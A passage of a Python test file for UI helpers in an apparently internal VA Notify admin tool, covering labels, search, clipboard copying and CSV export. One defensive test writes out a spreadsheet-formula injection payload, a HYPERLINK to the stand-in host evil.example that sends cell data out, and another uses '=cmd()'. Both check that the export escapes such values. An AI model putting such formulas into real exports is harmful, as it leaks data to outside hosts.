            "dev", "secret", created_key, "Service", "svc-1", include_endpoints=True
        )
        assert "dev.api.notifications.va.gov" in result
        assert "VA Notify Endpoints" in result

    def test_include_endpoints_false(self):
        created_key = {"name": "my-key", "id": "key-123", "expiry_date": "2025-12-31"}
        result = email_helpers._build_env_section(
            "dev", "secret", created_key, "Service", "svc-1", include_endpoints=False
        )
        assert "api.notifications.va.gov" not in result
        assert "VA Notify Endpoints" not in result
        # Still has key details
        assert "secret" in result
        assert "my-key" in result


class TestBuildKeyNameForEnv:
    def test_normal_key(self):
        result = page_api_key_service._build_key_name_for_env("dev", "myapp", False, False)
        assert result == "dev-myapp-key"

    def test_uuid_key(self):
        result = page_api_key_service._build_key_name_for_env("staging", "myapp", True, False)
        assert result == "staging-myapp-uuid-key"

    def test_test_key(self):
        result = page_api_key_service._build_key_name_for_env("prod", "myapp", False, True)
        assert result == "prod-myapp-test-key"

    def test_uuid_test_key(self):
        result = page_api_key_service._build_key_name_for_env("dev", "myapp", True, True)
        assert result == "dev-myapp-uuid-test-key"

    def test_env_alias_normalized(self):
        result = page_api_key_service._build_key_name_for_env("development", "myapp", False, False)
        assert result == "dev-myapp-key"


class TestFormatEnvironment:
    def test_returns_value(self):
        assert helpers.format_environment("dev") == "dev"

    def test_none_returns_unknown(self):
        assert helpers.format_environment(None) == "unknown"
        assert helpers.format_environment("") == "unknown"


class TestFormatServiceLabel:
    def test_returns_label(self):
        svc = MagicMock()
        svc.name = "My Service"
        svc.environment = "dev"
        assert helpers.format_service_label(svc) == "My Service (dev)"


class TestTruncateText:
    def test_none_returns_none(self):
        assert helpers.truncate_text(None) is None

    def test_short_text_unchanged(self):
        assert helpers.truncate_text("hello", 50) == "hello"

    def test_long_text_truncated(self):
        result = helpers.truncate_text("a" * 60, 50)
        assert result == "a" * 50 + "..."


class TestBuildServiceNameMap:
    def test_builds_map(self):
        svc1 = MagicMock()
        svc1.id = "id-1"
        svc1.name = "Service One"
        svc2 = MagicMock()
        svc2.id = "id-2"
        svc2.name = "Service Two"
        result = helpers.build_service_name_map([svc1, svc2])
        assert result == {"id-1": "Service One", "id-2": "Service Two"}

    def test_empty_list(self):
        assert helpers.build_service_name_map([]) == {}


class TestBuildUserEmailMap:
    def test_builds_map(self):
        user1 = MagicMock()
        user1.id = "user-1"
        user1.email_address = "one@example.com"
        user2 = MagicMock()
        user2.id = "user-2"
        user2.email_address = "two@example.com"
        result = helpers.build_user_email_map([user1, user2])
        assert result == {"user-1": "one@example.com", "user-2": "two@example.com"}

    def test_skips_users_without_email(self):
        user = MagicMock()
        user.id = "user-1"
        user.email_address = None
        assert helpers.build_user_email_map([user]) == {}

    def test_empty_list(self):
        assert helpers.build_user_email_map([]) == {}


class TestResolveUserEmail:
    def test_returns_email_when_known(self):
        assert helpers.resolve_user_email("user-1", {"user-1": "one@example.com"}) == "one@example.com"

    def test_falls_back_to_id_when_unknown(self):
        assert helpers.resolve_user_email("user-9", {"user-1": "one@example.com"}) == "user-9"

    def test_none_returns_empty(self):
        assert helpers.resolve_user_email(None, {}) == ""


class TestTruncateServiceName:
    def test_short_name_unchanged(self):
        assert helpers.truncate_service_name("Short Name") == "Short Name"

    def test_exact_limit_unchanged(self):
        name = "a" * 21
        assert helpers.truncate_service_name(name, 21) == name

    def test_long_name_truncated(self):
        name = "a" * 25
        assert helpers.truncate_service_name(name, 21) == "a" * 20 + "\u2026"

    def test_none_returns_empty(self):
        assert helpers.truncate_service_name(None) == ""

    def test_empty_returns_empty(self):
        assert helpers.truncate_service_name("") == ""

    def test_custom_limit(self):
        assert helpers.truncate_service_name("abcdef", 4) == "abc\u2026"


class TestResolveServiceName:
    def test_found_and_short(self):
        name_map = {"id-1": "Short"}
        assert helpers.resolve_service_name("id-1", name_map) == "Short"

    def test_found_and_truncated(self):
        name_map = {"id-1": "A Very Long Service Name Here"}
        result = helpers.resolve_service_name("id-1", name_map, 21)
        assert result == "A Very Long Service " + "\u2026"
        assert len(result) == 21

    def test_not_found_returns_service_id(self):
        result = helpers.resolve_service_name("unknown-id", {})
        assert result == "unknown-id"

    def test_none_service_id_returns_empty(self):
        assert helpers.resolve_service_name(None, {"a": "b"}) == ""

    def test_empty_service_id_returns_empty(self):
        assert helpers.resolve_service_name("", {"a": "b"}) == ""


class TestWithOption:
    def test_missing_value_is_injected(self):
        options = {"a": "Alpha"}
        result = helpers.with_option(options, "b", "Bravo")
        assert result == {"a": "Alpha", "b": "Bravo"}

    def test_existing_value_keeps_original_label(self):
        options = {"a": "Alpha"}
        result = helpers.with_option(options, "a", "Should Not Win")
        assert result == {"a": "Alpha"}

    def test_none_value_is_ignored(self):
        options = {"a": "Alpha"}
        assert helpers.with_option(options, None, "Bravo") == {"a": "Alpha"}

    def test_empty_string_value_is_ignored(self):
        options = {"a": "Alpha"}
        assert helpers.with_option(options, "", "Bravo") == {"a": "Alpha"}

    def test_label_defaults_to_value_with_suffix(self):
        result = helpers.with_option({}, "b")
        assert result == {"b": "b (not synced)"}

    def test_input_dict_is_not_mutated(self):
        options = {"a": "Alpha"}
        helpers.with_option(options, "b", "Bravo")
        assert options == {"a": "Alpha"}

    def test_pass_through_returns_a_copy(self):
        options = {"a": "Alpha"}
        result = helpers.with_option(options, "a")
        assert result is not options
        assert result == options


class _FakeSelect:
    def __init__(self):
        self.calls = []

    def set_options(self, options, *, value=...):
        self.calls.append((options, value))


class TestSetOptionsPreserving:
    def test_present_value_passes_options_through(self):
        fake = _FakeSelect()
        helpers.set_options_preserving(fake, {"a": "Alpha"}, "a")
        assert fake.calls == [({"a": "Alpha"}, "a")]

    def test_absent_value_is_injected_with_not_synced_label(self):
        fake = _FakeSelect()
        helpers.set_options_preserving(fake, {"a": "Alpha"}, "b")
        assert fake.calls == [({"a": "Alpha", "b": "b (not synced)"}, "b")]

    def test_absent_value_uses_explicit_label(self):
        fake = _FakeSelect()
        helpers.set_options_preserving(fake, {"a": "Alpha"}, "b", "Bravo")
        assert fake.calls == [({"a": "Alpha", "b": "Bravo"}, "b")]

    def test_none_value_leaves_options_unchanged(self):
        fake = _FakeSelect()
        helpers.set_options_preserving(fake, {"a": "Alpha"}, None)
        assert fake.calls == [({"a": "Alpha"}, None)]

    def test_options_and_value_arrive_in_a_single_call(self):
        fake = _FakeSelect()
        helpers.set_options_preserving(fake, {}, "b")
        assert len(fake.calls) == 1
        options, value = fake.calls[0]
        assert options == {"b": "b (not synced)"}
        assert value == "b"


class TestBuildServiceFilterOptions:
    @staticmethod
    def _service(svc_id="svc-1", name="Alpha", environment="dev"):
        return SimpleNamespace(id=svc_id, name=name, environment=environment)

    def test_sentinel_is_the_first_key(self):
        result = page_inbound_numbers.build_service_filter_options([self._service()])
        assert list(result)[0] == UNASSIGNED_SERVICE_FILTER
        assert result[UNASSIGNED_SERVICE_FILTER] == page_inbound_numbers.UNASSIGNED_FILTER_LABEL

    def test_services_follow_keyed_by_id(self):
        services = [self._service(), self._service(svc_id="svc-2", name="Bravo", environment="perf")]
        result = page_inbound_numbers.build_service_filter_options(services)
        assert list(result) == [UNASSIGNED_SERVICE_FILTER, "svc-1", "svc-2"]
        assert result["svc-1"] == "Alpha (dev)"
        assert result["svc-2"] == "Bravo (perf)"

    def test_empty_services_yields_only_the_sentinel(self):
        assert page_inbound_numbers.build_service_filter_options([]) == {
            UNASSIGNED_SERVICE_FILTER: page_inbound_numbers.UNASSIGNED_FILTER_LABEL
        }


class TestFullServiceName:
    @pytest.mark.parametrize("service_id", [None, ""])
    def test_falsy_service_id_returns_the_unassigned_label(self, service_id):
        result = page_inbound_numbers.full_service_name(service_id, {"svc-1": "Alpha"})
        assert result == page_inbound_numbers.UNASSIGNED_CELL_LABEL

    def test_known_id_returns_the_cached_name(self):
        assert page_inbound_numbers.full_service_name("svc-1", {"svc-1": "Alpha"}) == "Alpha"

    def test_unknown_id_returns_none_so_not_synced_suffix_survives(self):
        assert page_inbound_numbers.full_service_name("svc-9", {"svc-1": "Alpha"}) is None
        # The None is load-bearing: with_option falls back to its own suffix only on a
        # falsy label.  A bare service_id here would suppress it.
        assert helpers.with_option({}, "svc-9", None) == {"svc-9": "svc-9 (not synced)"}


class TestServiceCellLabel:
    def test_no_service_reads_as_unassigned(self):
        result = page_inbound_numbers.service_cell_label(None, {"svc-1": "Alpha"})
        assert result == page_inbound_numbers.UNASSIGNED_CELL_LABEL

    def test_known_id_returns_the_cached_name(self):
        assert page_inbound_numbers.service_cell_label("svc-1", {"svc-1": "Alpha"}) == "Alpha"

    def test_empty_cached_name_does_not_read_as_unassigned(self):
        # Regression guard.  upsert_services stores name="" for a null/absent API name,
        # and resolve_service_name returns "" for that -- indistinguishable from "no
        # service" if you gate on its return value instead of on service_id.  Claiming
        # an assigned number is unassigned is the one way this column can lie.
        result = page_inbound_numbers.service_cell_label("svc-1", {"svc-1": ""})
        assert result != page_inbound_numbers.UNASSIGNED_CELL_LABEL
        assert result == ""

    def test_unknown_id_falls_back_to_the_id(self):
        assert page_inbound_numbers.service_cell_label("svc-9", {"svc-1": "Alpha"}) == "svc-9"

    def test_long_name_is_truncated_like_the_shared_helper(self):
        name_map = {"svc-1": "A Very Long Service Name That Overflows"}
        assert page_inbound_numbers.service_cell_label("svc-1", name_map) == helpers.resolve_service_name(
            "svc-1", name_map
        )


class TestMatchesInboundSearch:
    @staticmethod
    def _number(num_id="n1", number="+12025551212", service_id="svc-1"):
        return SimpleNamespace(id=num_id, number=number, service_id=service_id)

    NAME_MAP = {"svc-1": "Alpha Team"}

    def test_matches_on_number(self):
        assert page_inbound_numbers.matches_inbound_search(self._number(), "2025551", self.NAME_MAP)

    def test_matches_on_id(self):
        assert page_inbound_numbers.matches_inbound_search(self._number(num_id="abc-9"), "abc", self.NAME_MAP)

    def test_matches_on_service_id(self):
        assert page_inbound_numbers.matches_inbound_search(self._number(), "svc-1", self.NAME_MAP)

    def test_matches_on_service_name_via_the_map(self):
        assert page_inbound_numbers.matches_inbound_search(self._number(), "alpha", self.NAME_MAP)

    def test_unassigned_query_matches_a_row_with_no_service(self):
        number = self._number(service_id=None)
        assert page_inbound_numbers.matches_inbound_search(number, "unassigned", self.NAME_MAP)

    def test_unassigned_query_does_not_match_an_assigned_row(self):
        assert not page_inbound_numbers.matches_inbound_search(self._number(), "unassigned", self.NAME_MAP)

    def test_assigned_row_named_unassigned_still_matches_via_its_name(self):
        # Matches for the right reason -- the name-map disjunct, not the label disjunct.
        name_map = {"svc-1": "Unassigned Claims Unit"}
        assert page_inbound_numbers.matches_inbound_search(self._number(), "unassigned", name_map)

    def test_empty_query_returns_true(self):
        assert page_inbound_numbers.matches_inbound_search(self._number(), "", self.NAME_MAP)

    def test_empty_query_returns_true_for_an_unassigned_row(self):
        assert page_inbound_numbers.matches_inbound_search(self._number(service_id=None), "", self.NAME_MAP)

    def test_non_matching_query_returns_false(self):
        assert not page_inbound_numbers.matches_inbound_search(self._number(), "zzzz", self.NAME_MAP)

    def test_null_fields_do_not_raise(self):
        number = SimpleNamespace(id=None, number=None, service_id=None)
        assert not page_inbound_numbers.matches_inbound_search(number, "zzzz", {})


class TestSmsProviderIdentifierOptions:
    @staticmethod
    def _provider(identifier="pinpoint", display_name="AWS Pinpoint", notification_type="sms"):
        return SimpleNamespace(
            id="provider-uuid-1",
            identifier=identifier,
            display_name=display_name,
            notification_type=notification_type,
        )

    def test_sms_provider_is_keyed_by_identifier(self):
        result = helpers.sms_provider_identifier_options([self._provider()])
        assert result == {"pinpoint": "AWS Pinpoint (pinpoint)"}

    def test_non_sms_provider_is_excluded(self):
        providers = [self._provider(identifier="ses", display_name="AWS SES", notification_type="email")]
        assert helpers.sms_provider_identifier_options(providers) == {}

    def test_null_identifier_is_excluded(self):
        assert helpers.sms_provider_identifier_options([self._provider(identifier=None)]) == {}

    def test_null_display_name_falls_back_to_identifier(self):
        result = helpers.sms_provider_identifier_options([self._provider(display_name=None)])
        assert result == {"pinpoint": "pinpoint (pinpoint)"}

    def test_empty_input_returns_empty_dict(self):
        assert helpers.sms_provider_identifier_options([]) == {}


class TestGetViewEnvironment:
    def test_empty_list_returns_none(self):
        original_state = _st.state
        _st.state = SharedTestState(environment="dev", view_environments=[])
        try:
            assert _st.get_view_environment() is None
        finally:
            _st.state = original_state

    def test_none_returns_none(self):
        original_state = _st.state
        _st.state = SharedTestState(environment="dev", view_environments=None)
        _st.state.view_environments = []  # post_init sets this
        try:
            assert _st.get_view_environment() is None
        finally:
            _st.state = original_state

    def test_single_env_returns_list(self):
        original_state = _st.state
        _st.state = SharedTestState(environment="dev", view_environments=["staging"])
        try:
            assert _st.get_view_environment() == ["staging"]
        finally:
            _st.state = original_state

    def test_multiple_envs_returns_list(self):
        original_state = _st.state
        _st.state = SharedTestState(environment="dev", view_environments=["dev", "staging"])
        try:
            assert _st.get_view_environment() == ["dev", "staging"]
        finally:
            _st.state = original_state


class TestSafeNotify:
    def test_calls_ui_notify(self):
        with patch("app.ui.state.ui.notify") as mock_notify:
            _st.safe_notify("hello", color="green")
            mock_notify.assert_called_once_with("hello", color="green")

    def test_catches_runtime_error(self):
        with patch("app.ui.state.ui.notify", side_effect=RuntimeError("no slot")):
            _st.safe_notify("hello")


class TestPageResponseTimeout:
    def test_constant_is_positive_float(self):
        assert isinstance(_st.PAGE_RESPONSE_TIMEOUT, float)
        assert _st.PAGE_RESPONSE_TIMEOUT > 0

    def test_constant_exceeds_default(self):
        # NiceGUI default is 3.0s; ours must be higher
        assert _st.PAGE_RESPONSE_TIMEOUT > 3.0


class TestFindMissingPersonalisation:
    def test_none_value(self):
        assert helpers.find_missing_personalisation({"a": None, "b": "ok"}) == "a"

    def test_empty_value(self):
        assert helpers.find_missing_personalisation({"a": "ok", "b": ""}) == "b"

    def test_all_present(self):
        assert helpers.find_missing_personalisation({"a": "ok", "b": "ok"}) is None

    def test_empty_dict(self):
        assert helpers.find_missing_personalisation({}) is None


class TestParseRecipients:
    def test_semicolon_split(self):
        assert helpers.parse_recipients("a@b.com;c@d.com") == ["a@b.com", "c@d.com"]

    def test_comma_split(self):
        assert helpers.parse_recipients("a@b.com,c@d.com") == ["a@b.com", "c@d.com"]

    def test_mixed_split(self):
        assert helpers.parse_recipients("a@b.com;c@d.com,e@f.com") == [
            "a@b.com",
            "c@d.com",
            "e@f.com",
        ]

    def test_empty(self):
        assert helpers.parse_recipients("") == []
        assert helpers.parse_recipients(None) == []


class TestWriteSendResults:
    def test_delegates_with_default_directory(self):
        """The only behavior this wrapper still owns is supplying ``SEND_RESULTS_DIR``;
        the writing itself is covered by tests/test_artifacts.py."""
        payload = {"total": 2, "results": [{"recipient": "a@b.com", "status": "sent"}]}
        with patch.object(helpers, "write_json_artifact", return_value="/written/path.json") as writer:
            result = helpers.write_send_results("send_responses", payload)
        writer.assert_called_once_with("send_responses", payload, helpers.SEND_RESULTS_DIR)
        assert result == "/written/path.json"


class TestParseFilterDate:
    def test_none(self):
        assert page_api_keys._parse_filter_date(None) is None

    def test_empty(self):
        assert page_api_keys._parse_filter_date("") is None

    def test_valid_date(self):
        from datetime import date

        assert page_api_keys._parse_filter_date("2025-06-15") == date(2025, 6, 15)

    def test_valid_iso_datetime(self):
        from datetime import date

        assert page_api_keys._parse_filter_date("2025-06-15T12:00:00Z") == date(2025, 6, 15)

    def test_invalid_date(self):
        assert page_api_keys._parse_filter_date("not-a-date") is None


class TestMatchesExpiryRange:
    def test_no_range_returns_true(self):
        assert page_api_keys._matches_expiry_range("2025-06-15", None, None) is True

    def test_no_expiry_with_range_returns_false(self):
        from datetime import date

        assert page_api_keys._matches_expiry_range(None, date(2025, 1, 1), None) is False
        assert page_api_keys._matches_expiry_range("", None, date(2025, 12, 31)) is False

    def test_before_start_returns_false(self):
        from datetime import date

        assert page_api_keys._matches_expiry_range("2025-01-01", date(2025, 6, 1), None) is False

    def test_after_end_returns_false(self):
        from datetime import date

        assert page_api_keys._matches_expiry_range("2025-12-31", None, date(2025, 6, 1)) is False

    def test_within_range_returns_true(self):
        from datetime import date

        assert page_api_keys._matches_expiry_range("2025-06-15", date(2025, 1, 1), date(2025, 12, 31)) is True


class TestMatchesSearch:
    def test_empty_search_returns_true(self):
        assert page_api_keys._matches_search("", "id1", "svc1", "My Service", "key-name", "user@example.com") is True

    def test_matches_key_id(self):
        assert page_api_keys._matches_search("id1", "id1", "svc1", "Svc", "key", "user") is True

    def test_matches_service_id(self):
        assert page_api_keys._matches_search("svc1", "id1", "svc1", "Svc", "key", "user") is True

    def test_matches_service_name(self):
        assert page_api_keys._matches_search("my svc", "id1", "svc1", "My Svc", "key", "user") is True

    def test_matches_name(self):
        assert page_api_keys._matches_search("key-name", "id1", "svc1", "Svc", "key-name", "user") is True

    def test_matches_created_by(self):
        assert page_api_keys._matches_search("alice", "id1", "svc1", "Svc", "key", "Alice") is True

    def test_no_match_returns_false(self):
        assert page_api_keys._matches_search("zzz", "id1", "svc1", "Svc", "key", "user") is False

    def test_none_fields_handled(self):
        assert page_api_keys._matches_search("test", None, None, "", None, None) is False

    def test_case_insensitive(self):
        assert page_api_keys._matches_search("alice", "id1", "svc1", "Svc", "key", "ALICE") is True

    def test_non_dict_raises(self):
        with pytest.raises(ValueError, match="Unexpected API response"):
            page_api_keys._extract_api_key_secret("not a dict")

    def test_missing_data_raises(self):
        with pytest.raises(ValueError, match="API key secret missing"):
            page_api_keys._extract_api_key_secret({})

    def test_empty_data_raises(self):
        with pytest.raises(ValueError, match="API key secret missing"):
            page_api_keys._extract_api_key_secret({"data": ""})

    def test_valid_data(self):
        assert page_api_keys._extract_api_key_secret({"data": "my-secret"}) == "my-secret"


class TestCopyToClipboard:
    def test_calls_run_javascript(self):
        with (
            patch("app.ui.helpers.ui.run_javascript") as mock_js,
            patch("app.ui.helpers.safe_notify") as mock_notify,
        ):
            helpers.copy_to_clipboard("hello")
            mock_js.assert_called_once()
            assert mock_js.call_args[0][0] == 'navigator.clipboard.writeText("hello")'
            mock_notify.assert_called_once_with('Copied "hello" to clipboard!', color="green")

    def test_payload_is_json_encoded(self):
        """Quotes and backslashes must not break out of the JS string literal."""
        with (
            patch("app.ui.helpers.ui.run_javascript") as mock_js,
            patch("app.ui.helpers.safe_notify"),
        ):
            helpers.copy_to_clipboard('a"b\\c')
            assert mock_js.call_args[0][0] == 'navigator.clipboard.writeText("a\\"b\\\\c")'

    def test_none_does_not_touch_clipboard(self):
        """A null service_id must not clobber the clipboard with an empty string."""
        with (
            patch("app.ui.helpers.ui.run_javascript") as mock_js,
            patch("app.ui.helpers.safe_notify") as mock_notify,
        ):
            helpers.copy_to_clipboard(None)
            mock_js.assert_not_called()
            mock_notify.assert_called_once_with("Nothing to copy", color="warning")

    def test_empty_string_does_not_touch_clipboard(self):
        with (
            patch("app.ui.helpers.ui.run_javascript") as mock_js,
            patch("app.ui.helpers.safe_notify") as mock_notify,
        ):
            helpers.copy_to_clipboard("")
            mock_js.assert_not_called()
            mock_notify.assert_called_once_with("Nothing to copy", color="warning")

    def test_zero_is_copied(self):
        """The guard tests the stringified value, so 0 copies as "0" rather than
        being swallowed as falsy.  0 is a real value a user may want."""
        with (
            patch("app.ui.helpers.ui.run_javascript") as mock_js,
            patch("app.ui.helpers.safe_notify") as mock_notify,
        ):
            helpers.copy_to_clipboard(0)
            mock_js.assert_called_once()
            assert mock_js.call_args[0][0] == 'navigator.clipboard.writeText("0")'
            mock_notify.assert_called_once_with('Copied "0" to clipboard!', color="green")

    def test_false_is_copied_as_python_repr(self):
        """Pins pre-existing behaviour: ``str(False)`` is ``"False"``, not JS ``"false"``.
        No COPYABLE_FIELDS entry is a boolean, so this path is not reachable today."""
        with (
            patch("app.ui.helpers.ui.run_javascript") as mock_js,
            patch("app.ui.helpers.safe_notify"),
        ):
            helpers.copy_to_clipboard(False)
            assert mock_js.call_args[0][0] == 'navigator.clipboard.writeText("False")'


class TestAddCopyableSlots:
    def test_adds_slots(self):
        mock_table = MagicMock()
        rows = [{"id": "svc-1", "name": "Test"}]
        helpers.add_copyable_slots(mock_table, rows)
        assert mock_table.add_slot.call_count == 2
        mock_table.on.assert_called_once()

    def test_empty_rows_no_slots(self):
        mock_table = MagicMock()
        helpers.add_copyable_slots(mock_table, [])
        mock_table.add_slot.assert_not_called()


class TestAddServiceContextMenu:
    def test_adds_slot_default_id_field(self):
        mock_table = MagicMock()
        helpers.add_service_context_menu(mock_table, column_name="service_id")
        mock_table.add_slot.assert_called_once()
        slot_name = mock_table.add_slot.call_args[0][0]
        assert slot_name == "body-cell-service_id"
        slot_html = mock_table.add_slot.call_args[0][1]
        assert "service_id" in slot_html
        assert "Copy Service Name" in slot_html
        assert "Copy Service ID" in slot_html
        mock_table.on.assert_called_once_with("svc-ctx-copy", ANY)

    def test_adds_slot_custom_id_field(self):
        mock_table = MagicMock()
        helpers.add_service_context_menu(mock_table, column_name="name", id_field="id")
        slot_name = mock_table.add_slot.call_args[0][0]
        assert slot_name == "body-cell-name"
        slot_html = mock_table.add_slot.call_args[0][1]
        assert "props.row['id']" in slot_html

    def test_slot_contains_context_menu(self):
        mock_table = MagicMock()
        helpers.add_service_context_menu(mock_table, column_name="service_id")
        slot_html = mock_table.add_slot.call_args[0][1]
        assert "context-menu" in slot_html
        assert "q-menu" in slot_html

    def test_event_handler_copies(self):
        mock_table = MagicMock()
        helpers.add_service_context_menu(mock_table, column_name="service_id")
        handler = mock_table.on.call_args[0][1]
        with (
            patch("app.ui.helpers.ui.run_javascript"),
            patch("app.ui.state.safe_notify"),
        ):
            handler(MagicMock(args="test-id-123"))


class TestAddCommItemContextMenu:
    def test_adds_slot(self):
        mock_table = MagicMock()
        helpers.add_comm_item_context_menu(mock_table, column_name="com_item")
        mock_table.add_slot.assert_called_once()
        slot_name = mock_table.add_slot.call_args[0][0]
        assert slot_name == "body-cell-com_item"
        slot_html = mock_table.add_slot.call_args[0][1]
        assert "Copy Com Item ID" in slot_html
        assert "Copy Com Item Name" in slot_html
        assert "Copy Com Item Number" in slot_html
        mock_table.on.assert_called_once_with("comm-ctx-copy", ANY)

    def test_slot_contains_context_menu(self):
        mock_table = MagicMock()
        helpers.add_comm_item_context_menu(mock_table, column_name="com_item")
        slot_html = mock_table.add_slot.call_args[0][1]
        assert "context-menu" in slot_html
        assert "q-menu" in slot_html
        assert "_comm_item_id" in slot_html
        assert "_comm_item_name" in slot_html
        assert "_comm_item_va_profile_item_id" in slot_html

    def test_event_handler_copies(self):
        mock_table = MagicMock()
        helpers.add_comm_item_context_menu(mock_table, column_name="com_item")
        handler = mock_table.on.call_args[0][1]
        with (
            patch("app.ui.helpers.ui.run_javascript"),
            patch("app.ui.state.safe_notify"),
        ):
            handler(MagicMock(args="comm-item-123"))


class TestMakeSortable:
    def test_adds_sortable(self):
        cols = [{"name": "id", "label": "ID"}, {"name": "name", "label": "Name"}]
        result = helpers.make_sortable(cols)
        assert all(c["sortable"] is True for c in result)
        assert result[0]["name"] == "id"


class TestMakeRowKey:
    def test_make_row_key_with_both_values(self):
        assert helpers.make_row_key("abc123", "dev") == "abc123:dev"

    def test_make_row_key_with_none_id(self):
        assert helpers.make_row_key(None, "dev") == ":dev"

    def test_make_row_key_with_none_environment(self):
        assert helpers.make_row_key("abc123", None) == "abc123:"

    def test_make_row_key_with_both_none(self):
        assert helpers.make_row_key(None, None) == ":"


class TestRowsToCsv:
    def test_basic_export(self):
        columns = [
            {"name": "id", "label": "ID", "field": "id"},
            {"name": "name", "label": "Name", "field": "name"},
        ]
        rows = [
            {"id": "1", "name": "Alice"},
            {"id": "2", "name": "Bob"},
        ]
        csv = helpers.rows_to_csv(rows, columns)
        lines = csv.strip().split("\r\n")
        assert lines[0] == "ID,Name"
        assert lines[1] == "1,Alice"
        assert lines[2] == "2,Bob"

    def test_excludes_internal_fields(self):
        columns = [
            {"name": "_row_key", "label": "Key", "field": "_row_key"},
            {"name": "id", "label": "ID", "field": "id"},
        ]
        rows = [{"_row_key": "internal", "id": "1"}]
        csv = helpers.rows_to_csv(rows, columns)
        assert "_row_key" not in csv
        assert "internal" not in csv
        assert "ID" in csv

    def test_handles_missing_fields(self):
        columns = [
            {"name": "id", "label": "ID", "field": "id"},
            {"name": "missing", "label": "Missing", "field": "missing"},
        ]
        rows = [{"id": "1"}]
        csv = helpers.rows_to_csv(rows, columns)
        lines = csv.strip().split("\r\n")
        assert lines[1] == "1,"

    @pytest.mark.parametrize("prefix", ["=", "+", "-", "@"])
    def test_escapes_spreadsheet_formula_prefixes(self, prefix):
        """A value beginning =, +, - or @ executes as a formula when opened in Excel.

        Every cell here is API-controlled text — service names, ids, and now the
        permissions column — so an unescaped leading formula character is code execution
        in the reviewer's spreadsheet.
        """
        payload = f'{prefix}HYPERLINK("http://evil.example/?"&A1,"click")'
        columns = [{"name": "permissions", "label": "Permissions", "field": "permissions"}]
        rows = [{"permissions": payload}]
        csv = helpers.rows_to_csv(rows, columns)
        cell = csv.strip().split("\r\n")[1]
        assert cell.lstrip('"').startswith(f"'{prefix}"), cell

    def test_does_not_escape_a_normal_value(self):
        columns = [{"name": "name", "label": "Name", "field": "name"}]
        rows = [{"name": "Veteran Appointment Reminders"}]
        csv = helpers.rows_to_csv(rows, columns)
        assert csv.strip().split("\r\n")[1] == "Veteran Appointment Reminders"

    def test_leaves_non_string_values_alone(self):
        # Only str values are prefixed; an int cannot carry a formula.
        columns = [{"name": "count", "label": "Count", "field": "count"}]
        rows = [{"count": 7}]
        csv = helpers.rows_to_csv(rows, columns)
        assert csv.strip().split("\r\n")[1] == "7"


class TestFullRecordExport:
    def test_model_to_export_dict_includes_all_columns_untruncated(self):
        from app.models import Template

        long_content = "x" * 500
        t = Template(
            id="t1",
            environment="dev",
            service_id="s1",
            name="n" * 80,
            template_type="email",
            content=long_content,
            created_at="2026-01-02T03:04:05.123456",
            reply_to_email="a@b.com",
        )
        data = helpers.model_to_export_dict(t, service_name="Full Service Name")
        expected = {c.key for c in sa_inspect(Template).column_attrs}
        assert expected <= set(data)
        assert data["content"] == long_content
        assert data["name"] == "n" * 80
        assert data["created_at"] == "2026-01-02T03:04:05.123456"
        assert data["service_name"] == "Full Service Name"

    @pytest.mark.parametrize(
        "model_name,column",
        [
            ("LocalApiKey", "key_secret"),
            ("User", "current_session_id"),
            ("InboundNumber", "auth_parameter"),
        ],
    )
    def test_known_secret_columns_are_denied(self, model_name, column):
        """Pins the known secrets. If a model column is renamed, this fails rather
        than the secret silently starting to export."""
        import app.models as models

        model = getattr(models, model_name)
        assert column in {c.key for c in sa_inspect(model).column_attrs}
        assert helpers.is_export_denied(column)

    def test_local_key_secret_never_exported(self):
        from app.models import LocalApiKey

        k = LocalApiKey(id=1, service_id="s", key_name="k", key_secret="SUPERSECRET", key_type="normal")
        data = helpers.model_to_export_dict(k, key_secret="bypass", api_token="tok")
        assert "key_secret" not in data
        assert "api_token" not in data
        assert "SUPERSECRET" not in helpers.dicts_to_csv([data])

    @pytest.mark.parametrize(
        "column",
        ["webhook_token", "client_secret", "password", "bearer_value", "private_key", "aws_credentials"],
    )
    def test_pattern_denies_unknown_secret_like_columns(self, column):
        assert helpers.is_export_denied(column)

    @pytest.mark.parametrize(
        "column",
        ["password_changed_at", "auth_type", "api_key_id", "sms_sender_specifics", "mobile_number", "email_address"],
    )
    def test_pattern_allows_non_secret_columns(self, column):
        assert not helpers.is_export_denied(column)

    def test_dicts_to_csv_json_none_and_formula_escape(self):
        rows = [
            {"id": "1", "specifics": {"b": 2, "a": 1}, "note": None, "_internal": "x"},
            {"id": "2", "extra": "=cmd()"},
        ]
        lines = helpers.dicts_to_csv(rows).strip().split("\r\n")
        assert lines[0] == "ID,Specifics,Note,Extra"
        assert lines[1] == '1,"{""a"":1,""b"":2}",,'
        assert lines[2] == "2,,,'=cmd()"

    def test_export_button_prefers_export_rows(self):
        captured = {}

        def capture_button(label, icon, on_click):
            captured["cb"] = on_click
            btn = MagicMock()
            btn.props = MagicMock(return_value=btn)
            return btn

        with (
            patch("app.ui.helpers.ui.button", side_effect=capture_button),
            patch("app.ui.helpers.download_csv") as mock_download,
        ):
            helpers.add_export_button(
                [{"name": "trunc..."}],
                [{"name": "name", "label": "Name", "field": "name"}],
                "x.csv",
                export_rows=lambda: [{"name": "full value"}],
            )
            captured["cb"]()
            content = mock_download.call_args[0][0]
            assert "full value" in content
            assert "trunc..." not in content


class TestCsvSingleLineEscaping:
    MARKDOWN = "# Heading\r\n\r\nHello ((name)),\n\n* item one\n\t* nested\nLiteral \\n and C:\\path\rend"

    def test_every_record_is_one_physical_line(self):
        rows = [{"id": "1", "content": self.MARKDOWN}, {"id": "2", "content": "plain"}]
        out = helpers.dicts_to_csv(rows)
        assert out.count("\r\n") == 3 and "\n" not in out.replace("\r\n", "")
        assert "\t" not in out

    def test_round_trips_through_csv_reader_and_unescape(self):
        import csv as _csv
        import io as _io

        out = helpers.dicts_to_csv([{"content": self.MARKDOWN}])
        cell = list(_csv.reader(_io.StringIO(out)))[1][0]
        normalized = self.MARKDOWN.replace("\r\n", "\n").replace("\r", "\n")
        assert helpers.unescape_csv_text(cell) == normalized

    UNICODE_BREAKS = "a\u2028b\u2029c\x85d\x0be\x0cf\x1cg\x1dh\x1ei literal \\u2028 j"

    def test_unicode_line_breaks_are_escaped(self):
        out = helpers.dicts_to_csv([{"content": self.UNICODE_BREAKS}])
        for ch in "\u2028\u2029\x85\x0b\x0c\x1c\x1d\x1e":
            assert ch not in out
        assert len(out.splitlines()) == 2  # str.splitlines honours all of them

    def test_unicode_line_breaks_round_trip(self):
        import csv as _csv
        import io as _io

        out = helpers.dicts_to_csv([{"content": self.UNICODE_BREAKS}])
        cell = list(_csv.reader(_io.StringIO(out)))[1][0]
